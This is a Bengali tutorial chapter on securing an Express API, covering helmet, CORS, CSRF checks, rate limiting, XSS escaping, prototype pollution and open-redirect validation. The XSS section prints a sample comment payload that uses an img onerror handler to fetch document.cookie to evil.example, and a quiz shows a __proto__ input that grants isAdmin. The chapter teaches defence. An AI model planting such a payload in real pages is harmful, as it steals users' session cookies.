# ৩৮. Web Security: API-র পাহারা

> **এই অধ্যায় শেষে পারবেন:** XSS, CSRF, CORS আর চাপ দিয়ে ভাঙার চেষ্টা চিনতে, প্রতিটির ঠিক ওষুধ দিতে।
>
> **আগে জানা দরকার:** [Express](./express), [Session](./auth)

## গল্প দিয়ে শুরু

রিনা দোকানে দামি তালা লাগালেন। চোর এল **মিতুর বন্ধু সেজে**, মিতুকেই দিয়ে দরজা খোলাল (CSRF)। আরেকজন কমেন্টের খাতায় এমন একটি বাক্য লিখল যা পড়লেই পাঠক চাবি বের করে দেন (XSS)। তৃতীয়জন এক মিনিটে দশ হাজারবার কলিংবেল বাজাল (DoS)। তালা একটিও ভাঙেনি! নিরাপত্তা মানে শুধু তালা নয়, প্রতিটি রাস্তা চেনা।

## সহজ করে ভাবুন: আক্রমণ আর ওষুধ

| আক্রমণ | কীভাবে | ওষুধ |
| --- | --- | --- |
| Injection | Input-কে code ভাবা | [Placeholder](./database), Zod |
| XSS | অন্যের লেখা script আপনার পাতায় চলে | Escape, CSP |
| CSRF | অন্য site আপনার cookie দিয়ে request পাঠায় | `SameSite`, Origin দেখা |
| IDOR | অন্যের id | [Authorization](./authorization) |
| চাপ | অগুনতি বা বিশাল request | Rate limit, size limit, timeout |

## কোডে দেখি

### ১. Helmet: এক লাইনে ডজনখানেক header

```bash
npm install express helmet cors express-rate-limit
```

```js [app.js]
import cors from "cors";
import express from "express";
import { rateLimit } from "express-rate-limit";
import helmet from "helmet";

export const app = express();
app.use(helmet());
app.use(cors({ origin: ["https://shop.example"], credentials: true, maxAge: 600 }));

app.use((req, res, next) => {
  const safe = ["GET", "HEAD", "OPTIONS"].includes(req.method);
  const from = req.headers["sec-fetch-site"];
  if (safe || !from || from === "same-origin" || req.headers.origin === "https://shop.example") return next();
  res.status(403).json({ error: "request from another site" });
});

app.use(express.json({ limit: "20kb" }));
app.use("/login", rateLimit({ windowMs: 15 * 60_000, limit: 3, standardHeaders: "draft-8", legacyHeaders: false, message: { error: "too many tries" } }));

app.post("/login", (req, res) => res.status(401).json({ error: "wrong email or password" }));
app.post("/transfer", (req, res) => res.json({ sent: req.body?.taka }));
app.get("/", (req, res) => res.send("<h1>Rina Tea</h1>"));
app.listen(3000);
```

```bash [Terminal ১]
node app.js
```

```bash
curl -i localhost:3000 | grep -iE '^(content-security|strict-tr|x-content|x-frame|x-powered)' | cut -c1-70
```

```text [আউটপুট]
Content-Security-Policy: default-src 'self';base-uri 'self';font-src '
Strict-Transport-Security: max-age=31536000; includeSubDomains
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
```

`X-Powered-By` নেই, বাকিগুলো browser-কে বলছে: বাইরের script চালাবে না, সবসময় HTTPS, ধরন অনুমান করবে না, অন্যের iframe-এ বসবে না।

### ২. CORS: পাহারা নয়, ছাড়

Browser নিজে থেকেই অন্য site-এর JavaScript-কে আপনার উত্তর **পড়তে** দেয় না। CORS সেই নিয়মে ছাড় দেয়।

```bash
check() { echo "$1 -> $(curl -i -H "Origin: $1" localhost:3000 | grep -i '^access-control-allow-origin')"; }
check https://shop.example
check https://evil.example
```

```text [আউটপুট]
https://shop.example -> Access-Control-Allow-Origin: https://shop.example
https://evil.example ->
```

- `curl`, server বা mobile app CORS মানে না। তাই CORS দিয়ে API লুকানো যায় না
- `origin: true` আর `credentials: true` একসাথে = সব site-কে আপনার user-এর হয়ে পড়ার অনুমতি। কখনো নয়

### ৩. CSRF: অন্যের পাতা থেকে

```bash
post() { curl -w ' [%{http_code}]\n' -H 'content-type: application/json' -d '{"taka":500}' "$@" localhost:3000/transfer; }
post -H 'Sec-Fetch-Site: same-origin'
post -H 'Sec-Fetch-Site: cross-site' -H 'Origin: https://evil.example'
post -H 'Sec-Fetch-Site: cross-site' -H 'Origin: https://shop.example'
```

```text [আউটপুট]
{"sent":500} [200]
{"error":"request from another site"} [403]
{"sent":500} [200]
```

`Sec-Fetch-Site` browser নিজে বসায়, পাতার script বদলাতে পারে না। সাথে cookie-তে `SameSite=Lax`, আর **`GET` দিয়ে কখনো কিছু না বদলানো**। তিনটি মিলে আলাদা CSRF token ছাড়াই চলে।

### ৪. চেষ্টার সীমা

```bash
for i in 1 2 3 4; do curl -X POST -w ' [%{http_code}]\n' localhost:3000/login; done
curl -i -X POST localhost:3000/login | grep -iE '^(ratelimit|retry)' | sed 's/pk=:[^:]*:/pk=.../'
```

```text [আউটপুট]
{"error":"wrong email or password"} [401]
{"error":"wrong email or password"} [401]
{"error":"wrong email or password"} [401]
{"error":"too many tries"} [429]
RateLimit: "3-in-15min"; r=0; t=900
RateLimit-Policy: "3-in-15min"; q=3; w=900; pk=...
Retry-After: 900
```

অনেক copy চললে গুনতি রাখুন Redis-এ (`rate-limit-redis`)। আর nginx-এর পেছনে থাকলে `app.set("trust proxy", 1)`, নইলে সবার IP একই দেখায়। `true` দেবেন না: তখন যে কেউ নকল `X-Forwarded-For` দিতে পারে।

## XSS: নিজের চোখে

```js [xss.js]
const comments = [`Nice tea!`, `<img src=x onerror="fetch('https://evil.example/?c=' + document.cookie)">`];

const escape = (text) => text.replace(/[&<>"']/g, (c) => `&#${c.charCodeAt(0)};`);
const html = (parts, ...values) => parts.reduce((all, part, i) => all + escape(String(values[i - 1])) + part);

console.log(`<li>${comments[1]}</li>`);
console.log(html`<li>${comments[1]}</li>`);
```

```text [আউটপুট]
<li><img src=x onerror="fetch('https://evil.example/?c=' + document.cookie)"></li>
<li>&#60;img src=x onerror=&#34;fetch(&#39;https://evil.example/?c=&#39; + document.cookie)&#34;&#62;</li>
```

প্রথমটি browser চালাবে, দ্বিতীয়টি শুধু লেখা হয়ে দেখাবে। React, Vue, EJS-এর `<%= %>` নিজেরাই escape করে। বিপদ `dangerouslySetInnerHTML`, `v-html`, `<%- %>`-এ। ব্যবহারকারীর HTML রাখতেই হলে `sanitize-html`।

**CSP** দ্বিতীয় দেয়াল: কোনোভাবে script ঢুকলেও browser চালাবে না। তাই `'unsafe-inline'` যোগ করে CSP-কে অকেজো করবেন না।

## বলুন তো, কী ছাপবে?

```js
const settings = {};
const merge = (to, from) => {
  for (const key of Object.keys(from)) {
    if (typeof from[key] === "object") merge((to[key] ??= {}), from[key]);
    else to[key] = from[key];
  }
};
merge(settings, JSON.parse('{"__proto__":{"isAdmin":true}}'));
console.log(settings.isAdmin, {}.isAdmin);
```

::: details উত্তর দেখুন
```text [আউটপুট]
true true
```

একদম আলাদা, খালি একটি object-ও admin হয়ে গেল! একে বলে **prototype pollution**: `__proto__` দিয়ে সব object-এর পূর্বপুরুষে লেখা। Input আগে Zod দিয়ে ছাঁকুন, নিজের `merge` না লিখে `{ ...a, ...b }` বা `structuredClone`, আর বাইরের চাবি রাখতে `Map` বা `Object.create(null)`।
:::

## সাধারণ ভুল

**১. CORS error দেখে `cors()` দিয়ে সব খোলা।** Origin-এর তালিকা দিন।

**২. `express.json({ limit: "50mb" })` সবখানে।** বড়টি শুধু দরকারি route-এ।

**৩. Error-এ stack trace পাঠানো।** ভেতরের path ও library ফাঁস। ([Middleware](./advanced-express))

**৪. Regex `/^(a+)+$/` দিয়ে input যাচাই।** এক request-ই event loop আটকে দেয় (**ReDoS**)। দৈর্ঘ্য আগে, regex সরল।

## পাঁচ লাইনে সারাংশ

1. helmet, size limit, rate limit: প্রথম দিনেই।
2. CORS ছাড় দেয়, পাহারা দেয় না।
3. GET কখনো কিছু বদলায় না।
4. লেখা দেখানোর আগে escape।
5. Input আগে schema, পরে কাজ।

## নিজেকে যাচাই করুন

**১. HTTPS কে দেয়?**

::: details উত্তর
সাধারণত সামনের nginx, Caddy বা cloud। App ভেতরে HTTP। ([Docker](./docker))
:::

**২. API শুধু JSON দেয়, helmet লাগে?**

::: details উত্তর
হ্যাঁ, `nosniff` আর HSTS তবু কাজে লাগে, খরচ নেই।
:::

**৩. OWASP Top 10 কী?**

::: details উত্তর
সবচেয়ে সাধারণ দুর্বলতার তালিকা। প্রথমটি বহুদিন ধরে access control, মানে [আগের অধ্যায়](./authorization)।
:::

## হাতে-কলমে

`isSafeNext(url)` লিখুন: login-এর পরে `?next=/orders`-এ পাঠানোর আগে দেখবে ঠিকানাটি নিজের site-এর কি না (**open redirect** ঠেকাতে)।

::: details সমাধান
```js [next.js]
const ORIGIN = "https://shop.example";
export function safeNext(next) {
  const url = URL.parse(String(next ?? "/"), ORIGIN);
  return url?.origin === ORIGIN ? url.pathname + url.search : "/";
}
for (const next of ["/orders?page=2", "https://evil.example", "//evil.example", "/\\evil.example", "javascript:alert(1)", undefined]) {
  console.log(String(next).padEnd(22), safeNext(next));
}
```

```text [আউটপুট]
/orders?page=2         /orders?page=2
https://evil.example   /
//evil.example         /
/\evil.example         /
javascript:alert(1)    /
undefined              /
```

`startsWith("/")` যথেষ্ট নয়: `//evil.example`-ও `/` দিয়ে শুরু।
:::

## রিভিশন

- পাঁচটি আক্রমণ, পাঁচটি ওষুধ
- CORS কাকে আটকায়, কাকে আটকায় না?
- CSRF ঠেকাতে তিনটি জিনিস?
